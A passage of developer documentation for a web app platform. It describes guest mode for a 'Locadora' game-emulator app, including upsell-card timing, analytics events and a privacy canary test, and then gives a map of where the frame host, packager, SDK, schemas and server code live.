- **The sign-up card** ("Gostou da Locadora?", `components/apps-landing/locadora-guest-upsell.tsx`) is drawn by the page over the corner of the player, never inside the game's picture, and only at a calm moment the app reports through `ui.activity`: a pause after 5 minutes of play, an eject after 30 seconds of play, or a frame left paused or on the shelf for a minute after any play (`UpsellMoments` in `client/src/lib/locadora-guest.ts`). At most once a day per device and once per visit; "Agora não" keeps it away for a week; `playing` takes it away. Its lines are `UPSELL_CLAIMS` through `claimView`, so cloud saves read "em breve" until `locadora_saves_announced`. The one button carries `?ref=locadora-guest` through sign-up (the acquisition stash).
- **Measurement**: `locadora_guest_start`, `locadora_guest_upsell_shown`, `locadora_guest_signup_click`, names only, through `track()`. The Google tag never loads on `/apps*` or `/locadora*`.
- **What Locadora does differently** when `hello.guest` is true (1.0.4): it never opens the account saves or probes the share, opens on the Balcão with "Botar fita" focused instead of the welcome, takes the pending cartridge at once when `hello.pendingFile` says so, adds the browser-only line to its receipt, and reports `ui.activity` (`apps/locadora/src/activity.ts`).
- **Proof**: `client/e2e/locadora-guest/canary.spec.ts` (`pnpm --filter @pqp/client e2e:locadora-guest`, in CI with the apps sandbox job) plays a generated SNES pattern with a canary title through the real picker and fails if the title, the file name or the file's hash (hex, base64, base64url) is in any request's URL, headers or body, or if the page calls the API for anything but the public config.

## Where things live

- The frame host: `client/src/lib/apps/` (`bridge-host.ts`, `frame-controller.ts`, `frame-policy.ts`, `types.ts` for the transport interface), `client/src/components/apps/app-frame.tsx`; browser suite `client/e2e/app-frame/`.
- The packager: `tools/apps-build/` (`bundle.mts` builds one app, `html.mts` SRI and the entry page rules, `headers.mts` CSP and `_headers`, `catalog.mts` the catalog and immutability, `dev-server.mts`, `cli.mts`). Apps: `apps/<name>/`. Output: `dist-apps/` (git-ignored); the committed result is `server/src/apps/catalog.json`.
- The public docs for app builders: `docs-apps/` (VitePress, `pnpm docs:apps`), written from this file and the code. The SDK's npm release is prepared but not done: `packages/app-sdk/PUBLISHING.md`.
- The SDK: `packages/app-sdk/` (`@pqp/app-sdk`). `connect()` in `connect.ts`, the request and push plumbing in `client.ts`, the public object in `app.ts`. Tests use a fake host on a real `MessageChannel` (`fake-host.fixture.ts`).
- Zod schemas, validator and constants: `packages/shared/src/apps/manifest.ts`
- Presence formatter: `packages/shared/src/apps/presence.ts`
- Bridge contract: `packages/shared/src/apps/bridge.ts`; WebSocket frames: `packages/shared/src/apps/frames.ts`; shared JSON, seat id and end reason pieces: `common.ts`; roster and JSON caps beyond the manifest's: `limits.ts`
- JSON Schema for third parties: `packages/shared/schemas/app-manifest-1.schema.json`
- Fixtures: `packages/shared/fixtures/app-manifests/` (`valid-*`, `invalid-schema-*` rejected by both schemas, `invalid-rule-*` accepted by the JSON Schema and rejected by the validator)
- Tests: `packages/shared/src/apps/*.test.ts`. The parity test runs both schemas over every fixture, so the JSON file and the zod schema cannot drift apart. Change one, change the other, add a fixture.
- Availability, catalog, config: `server/src/apps/{availability,catalog,config,origin}.ts`, route in `server/src/api/app-routes.ts`, client contract `packages/shared/src/apps/config.ts`
